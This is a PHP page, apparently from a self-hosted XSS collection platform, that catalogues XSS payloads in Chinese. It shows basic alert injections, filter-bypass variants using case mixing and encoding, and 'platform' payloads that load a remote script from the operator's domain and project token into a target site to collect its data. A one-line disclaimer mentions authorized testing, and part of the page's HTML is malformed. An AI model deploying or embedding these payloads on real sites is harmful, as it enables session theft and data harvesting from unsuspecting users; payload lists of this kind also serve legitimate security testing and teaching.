<?php
// 页面标题
$pageTitle = 'XSS Payload 示例';

// 引入头部
require_once 'includes/header.php';

// 检查用户是否已登录
if(!Session::isLoggedIn()) {
    Utils::redirect('login.php');
}
?>

<div class="container py-4">
    <div class="row mb-4">
        <div class="col-12">
            <div class="glass-card">
                <div class="d-flex justify-content-between align-items-center mb-3">
                    <div>
                        <h2 class="mb-1"><i class="bi bi-code-slash me-2"></i>XSS Payload 示例</h2>
                        <p class="text-muted mb-0">以下是一些常用的XSS Payload示例，可用于测试您的XSS平台</p>
                    </div>
                    <div class="d-none d-md-block">
                        <a href="projects.php" class="btn btn-outline-primary me-2">
                            <i class="bi bi-diagram-3 me-1"></i>项目列表
                        </a>
                        <a href="project-create.php" class="btn btn-primary">
                            <i class="bi bi-plus-circle me-1"></i>创建项目
                        </a>
                    </div>
                </div>
                
                <div class="alert alert-warning d-flex align-items-center">
                    <i class="bi bi-exclamation-triangle-fill me-2 fs-5"></i>
                    <div>
                        <strong>安全提示：</strong>这些Payload仅供安全测试和教育目的使用，请勿用于非法用途。确保在获得授权的环境中进行测试。
                    </div>
                </div>
            </div>
        </div>
    </div>
    
    <div class="row mb-4">
        <div class="col-md-3 mb-4 mb-md-0">
            <div class="glass-card h-100">
                <h5 class="mb-3"><i class="bi bi-search me-2"></i>搜索Payload</h5>
                <div class="input-group mb-3">
                    <span class="input-group-text"><i class="bi bi-search"></i></span>
                    <input type="text" class="form-control" id="payloadSearch" placeholder="搜索Payload...">
                </div>
                
                <div class="list-group payload-filter mb-3">
                    <a href="#" class="list-group-item list-group-item-action active" data-filter="all">所有Payload</a>
                    <a href="#" class="list-group-item list-group-item-action" data-filter="basic">基础XSS</a>
                    <a href="#" class="list-group-item list-group-item-action" data-filter="advanced">高级XSS</a>
                    <a href="#" class="list-group-item list-group-item-action" data-filter="bypass">绕过过滤器</a>
                    <a href="#" class="list-group-item list-group-item-action" data-filter="platform">平台专用</a>
                </div>
                
                <div class="d-grid gap-2 d-md-none">
                    <a href="projects.php" class="btn btn-outline-primary">
                        <i class="bi bi-diagram-3 me-1"></i>项目列表
                    </a>
                    <a href="project-create.php" class="btn btn-primary">
                        <i class="bi bi-plus-circle me-1"></i>创建项目
                    </a>
                </div>
            </div>
        </div>
        
        <div class="col-md-9">
            <div class="glass-card">
                <div class="accordion" id="xssPayloadsAccordion">
        <!-- 基础XSS Payload -->
        <div class="accordion-item">
            <h2 class="accordion-header" id="headingBasic">
                <button class="accordion-button" type="button" data-bs-toggle="collapse" data-bs-target="#collapseBasic" aria-expanded="true" aria-controls="collapseBasic">
                    基础XSS Payload
                </button>
            </h2>
            <div id="collapseBasic" class="accordion-collapse collapse show" aria-labelledby="headingBasic" data-bs-parent="#xssPayloadsAccordion">
                <div class="accordion-body">
                    <div class="table-responsive">
                        <table class="table table-bordered">
                            <thead>
                                <tr>
                                    <th>描述</th>
                                    <th>Payload</th>
                                </tr>
                            </thead>
                            <tbody>
                                <tr>
                                    <td>基本弹窗</td>
                                    <td><code>&lt;script&gt;alert('XSS');&lt;/script&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>图片标签XSS</td>
                                    <td><code>&lt;img src="x" onerror="alert('XSS')"&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>SVG标签XSS</td>
                                    <td><code>&lt;svg onload="alert('XSS')"&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>Body标签XSS</td>
                                    <td><code>&lt;body onload="alert('XSS')"&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>Input标签XSS</td>
                                    <td><code>&lt;input type="text" value="" autofocus onfocus="alert('XSS')"&gt;</code></td>
                                </tr>
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>
        </div>
        
        <!-- 高级XSS Payload -->
        <div class="accordion-item">
            <h2 class="accordion-header" id="headingAdvanced">
                <button class="accordion-button collapsed" type="button" data-bs-toggle="collapse" data-bs-target="#collapseAdvanced" aria-expanded="false" aria-controls="collapseAdvanced">
                    高级XSS Payload
                </button>
            </h2>
            <div id="collapseAdvanced" class="accordion-collapse collapse" aria-labelledby="headingAdvanced" data-bs-parent="#xssPayloadsAccordion">
                <div class="accordion-body">
                    <div class="table-responsive">
                        <table class="table table-bordered">
                            <thead>
                                <tr>
                                    <th>描述</th>
                                    <th>Payload</th>
                                </tr>
                            </thead>
                            <tbody>
                                <tr>
                                    <td>JavaScript伪协议</td>
                                    <td><code>&lt;a href="javascript:alert('XSS')"&gt;点击我&lt;/a&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>Data URI</td>
                                    <td><code>&lt;iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk7PC9zY3JpcHQ+"&gt;&lt;/iframe&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>事件处理程序</td>
                                    <td><code>&lt;div onmouseover="alert('XSS')"&gt;将鼠标悬停在此处&lt;/div&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>CSS注入</td>
                                    <td><code>&lt;div style="background-image: url('javascript:alert(\"XSS\")')"&gt;CSS XSS&lt;/div&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>DOM XSS</td>
                                    <td><code>&lt;script&gt;document.write("&lt;img src='x' onerror='alert(\"XSS\")'&gt;");&lt;/script&gt;</code></td>
                                </tr>
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>
        </div>
        
        <!-- 绕过过滤器的XSS Payload -->
        <div class="accordion-item">
            <h2 class="accordion-header" id="headingBypass">
                <button class="accordion-button collapsed" type="button" data-bs-toggle="collapse" data-bs-target="#collapseBypass" aria-expanded="false" aria-controls="collapseBypass">
                    绕过过滤器的XSS Payload
                </button>
            </h2>
            <div id="collapseBypass" class="accordion-collapse collapse" aria-labelledby="headingBypass" data-bs-parent="#xssPayloadsAccordion">
                <div class="accordion-body">
                    <div class="table-responsive">
                        <table class="table table-bordered">
                            <thead>
                                <tr>
                                    <th>描述</th>
                                    <th>Payload</th>
                                </tr>
                            </thead>
                            <tbody>
                                <tr>
                                    <td>大小写混合</td>
                                    <td><code>&lt;ScRiPt&gt;alert('XSS');&lt;/sCrIpT&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>HTML实体编码</td>
                                    <td><code>&lt;img src="x" onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x27;&#x58;&#x53;&#x53;&#x27;&#x29;"&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>双重编码</td>
                                    <td><code>&lt;img src="x" onerror="eval('\\x61\\x6C\\x65\\x72\\x74\\x28\\x27\\x58\\x53\\x53\\x27\\x29')"&gt;</code></td>
                                </tr>
                                <tr>
                                    <td>无引号XSS</td>
                                    <td><code>&lt;img src=x onerror=alert(String.fromCharCode(88,83,83))&gt;</code></td>
                                </tr>
                                                <td>
                                                    
                                                </td>
                                            </tr>
                                        </tbody>
                                    </table>
                                </div>
                            </div>
                        </div>
                    </div>
                    
                    <!-- XSS平台专用Payload -->
                    <div class="accordion-item payload-category" data-category="platform">
                        <h2 class="accordion-header" id="headingPlatform">
                            <button class="accordion-button collapsed" type="button" data-bs-toggle="collapse" data-bs-target="#collapsePlatform" aria-expanded="false" aria-controls="collapsePlatform">
                                <i class="bi bi-4-circle me-2"></i>XSS平台专用Payload
                            </button>
                        </h2>
                        <div id="collapsePlatform" class="accordion-collapse collapse" aria-labelledby="headingPlatform" data-bs-parent="#xssPayloadsAccordion">
                            <div class="accordion-body">
                                <p class="text-muted mb-3">以下是一些可以与本XSS平台配合使用的Payload示例，用于收集目标网站的数据</p>
                                
                                <div class="alert alert-info d-flex align-items-center mb-3">
                                    <i class="bi bi-info-circle-fill me-2"></i>
                                    <div>
                                        <strong>提示：</strong>使用以下Payload时，请将"您的域名"和"您的项目token"替换为实际值。
                                    </div>
                                </div>
                                
                                <div class="table-responsive">
                                    <table class="table table-striped table-hover">
                                        <thead class="table-light">
                                            <tr>
                                                <th style="width: 30%">描述</th>
                                                <th>Payload</th>
                                                <th style="width: 100px">操作</th>
                                            </tr>
                                        </thead>
                                        <tbody>
                                            <tr class="payload-item">
                                                <td>
                                                    <span class="fw-medium">直接引入XSS平台JS</span>
                                                    <div class="small text-muted">最简单的方式，直接引入平台JS</div>
                                                </td>
                                                <td>
                                                    <div class="position-relative">
                                                        <pre class="payload-code mb-0"><code>&lt;script src="http://您的域名/js/xss/您的项目token.js"&gt;&lt;/script&gt;</code></pre>
                                                    </div>
                                                </td>
                                                <td>
                                                    
                                                </td>
                                            </tr>
                                            <tr class="payload-item">
                                                <td>
                                                    <span class="fw-medium">动态加载XSS平台JS</span>
                                                    <div class="small text-muted">通过DOM操作动态加载脚本</div>
                                                </td>
                                                <td>
                                                    <div class="position-relative">
                                                        <pre class="payload-code mb-0"><code>&lt;script&gt;var s=document.createElement('script');s.src='http://您的域名/js/xss/您的项目token.js';document.body.appendChild(s);&lt;/script&gt;</code></pre>
                                                    </div>
                                                </td>
                                                <td>
                                                   
                                                </td>
                                            </tr>
                                            <tr class="payload-item">
                                                <td>
                                                    <span class="fw-medium">图片标签加载XSS平台JS</span>
                                                    <div class="small text-muted">利用图片加载失败事件加载脚本</div>
                                                </td>
                                                <td>
                                                    <div class="position-relative">
                                                        <pre class="payload-code mb-0"><code>&lt;img src="x" onerror="var s=document.createElement('script');s.src='http://您的域名/js/xss/您的项目token.js';document.body.appendChild(s);"&gt;</code></pre>
                                                    </div>
                                                </td>
                                                <td>
                                                   
                                                </td>
                                            </tr>
                                            <tr class="payload-item">
                                                <td>
                                                    <span class="fw-medium">iframe加载XSS平台JS</span>
                                                    <div class="small text-muted">使用iframe的JavaScript协议加载脚本</div>
                                                </td>
                                                <td>
                                                    <div class="position-relative">
                                                        <pre class="payload-code mb-0"><code>&lt;iframe src="javascript:var s=document.createElement('script');s.src='http://您的域名/js/xss/您的项目token.js';document.body.appendChild(s);"&gt;&lt;/iframe&gt;</code></pre>
                                                    </div>
                                                </td>
                                                <td>
                                                   
                                                </td>
                                            </tr>
                                            <tr class="payload-item">
                                                <td>
                                                    <span class="fw-medium">JSONP加载XSS平台JS</span>
                                                    <div class="small text-muted">利用JSONP回调函数加载脚本</div>
                                                </td>
                                                <td>
                                                    <div class="position-relative">
                                                        <pre class="payload-code mb-0"><code>&lt;script&gt;function callback(){var s=document.createElement('script');s.src='http://您的域名/js/xss/您的项目token.js';document.body.appendChild(s);}&lt;/script&gt;&lt;script src="https://example.com/api/jsonp?callback=callback"&gt;&lt;/script&gt;</code></pre>
                                                    </div>
                                                </td>
                                                <td>
                                                   
                                                </td>
                                            </tr>
                                        </tbody>
                                    </table>
                                </div>
                                
                                <div class="card mt-4 border-primary">
                                    <div class="card-header bg-primary text-white">
                                        <i class="bi bi-gear-fill me-2"></i>项目配置示例
                                    </div>
                                    <div class="card-body">
                                        <div class="row">
                                            <div class="col-md-6 mb-3 mb-md-0">
                                                <h6 class="card-subtitle mb-2 text-muted">项目Token获取方式</h6>
                                                <p class="card-text">
                                                    1. 在<a href="projects.php">项目列表</a>中创建新项目<br>
                                                    2. 进入项目详情页面<br>
                                                    3. 复制生成的项目Token<br>
                                                    4. 将Token替换到Payload中的"您的项目token"位置
                                                </p>
                                            </div>
                                            <div class="col-md-6">
                                                <h6 class="card-subtitle mb-2 text-muted">域名配置</h6>
                                                <p class="card-text">
                                                    将Payload中的"您的域名"替换为：<br>
                                                    <code class="bg-light p-1 rounded"><?php echo $_SERVER['HTTP_HOST']; ?></code><br>
                                                    或您配置的其他可访问域名
                                                </p>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</div>

<script>
document.addEventListener('DOMContentLoaded', function() {
    // 复制按钮功能
    const copyButtons = document.querySelectorAll('.copy-btn');
    copyButtons.forEach(button => {
        button.addEventListener('click', function() {
            const payload = this.getAttribute('data-payload');
            copyToClipboard(payload);
            
            // 显示复制成功提示
            const originalHTML = this.innerHTML;
            this.innerHTML = '<i class="bi bi-check-lg"></i>';
            this.classList.remove('btn-outline-primary');
            this.classList.add('btn-success');
            
            setTimeout(() => {
                this.innerHTML = originalHTML;
                this.classList.remove('btn-success');
                this.classList.add('btn-outline-primary');
            }, 1500);
        });
    });
    
    // 搜索功能
    const searchInput = document.getElementById('payloadSearch');
    if(searchInput) {
        searchInput.addEventListener('input', function() {
            const searchTerm = this.value.toLowerCase();
            filterPayloads(searchTerm);
        });
    }
    
    // 过滤器功能
    const filterLinks = document.querySelectorAll('.payload-filter a');
    filterLinks.forEach(link => {
        link.addEventListener('click', function(e) {
            e.preventDefault();
            
            // 更新活动状态
            filterLinks.forEach(l => l.classList.remove('active'));
            this.classList.add('active');
            
            const filter = this.getAttribute('data-filter');
            filterByCategory(filter);
        });
    });
    
    // 复制到剪贴板函数
    function copyToClipboard(text) {
        // 创建临时textarea元素
        const textarea = document.createElement('textarea');
        textarea.value = text;
        textarea.setAttribute('readonly', '');
        textarea.style.position = 'absolute';
        textarea.style.left = '-9999px';
        document.body.appendChild(textarea);
        
        // 选择并复制文本
        textarea.select();
        document.execCommand('copy');
        
        // 移除临时元素
        document.body.removeChild(textarea);
    }
    
    // 按搜索词过滤Payload
    function filterPayloads(searchTerm) {
        const payloadItems = document.querySelectorAll('.payload-item');
        
        payloadItems.forEach(item => {
            const payloadText = item.textContent.toLowerCase();
            const isVisible = payloadText.includes(searchTerm);
            
            item.style.display = isVisible ? '' : 'none';
        });
        
        // 检查每个类别是否有可见项目
        const categories = document.querySelectorAll('.payload-category');
        categories.forEach(category => {
            const visibleItems = Array.from(category.querySelectorAll('.payload-item')).filter(item => {
                return item.style.display !== 'none';
            });
            
            // 如果类别中没有可见项目，折叠该类别
            const collapseElement = category.querySelector('.accordion-collapse');
            const headerButton = category.querySelector('.accordion-button');
            
            if(visibleItems.length === 0) {
                category.style.display = 'none';
            } else {
                category.style.display = '';
                
                // 如果搜索词不为空，展开包含匹配项的类别
                if(searchTerm && headerButton.classList.contains('collapsed')) {
                    headerButton.classList.remove('collapsed');
                    collapseElement.classList.add('show');
                }
            }
        });
    }
    
    // 按类别过滤Payload
    function filterByCategory(category) {
        const categories = document.querySelectorAll('.payload-category');
        
        if(category === 'all') {
            categories.forEach(cat => {
                cat.style.display = '';
            });
        } else {
            categories.forEach(cat => {
                if(cat.getAttribute('data-category') === category) {
                    cat.style.display = '';
                    
                    // 展开选中的类别
                    const headerButton = cat.querySelector('.accordion-button');
                    const collapseElement = cat.querySelector('.accordion-collapse');
                    
                    if(headerButton.classList.contains('collapsed')) {
                        headerButton.classList.remove('collapsed');
                        collapseElement.classList.add('show');
                    }
                } else {
                    cat.style.display = 'none';
                }
            });
        }
        
        // 清除搜索框
        const searchInput = document.getElementById('payloadSearch');
        if(searchInput) {
            searchInput.value = '';
        }
    }
    
    // 添加代码高亮样式
    const payloadCodes = document.querySelectorAll('.payload-code');
    payloadCodes.forEach(code => {
        code.style.backgroundColor = '#f8f9fa';
        code.style.padding = '0.5rem';
        code.style.borderRadius = '0.25rem';
        code.style.fontSize = '0.875rem';
        code.style.overflowX = 'auto';
        code.style.whiteSpace = 'pre-wrap';
        code.style.wordBreak = 'break-all';
    });
});
</script>

<?php
// 引入底部
require_once 'includes/footer.php';
?>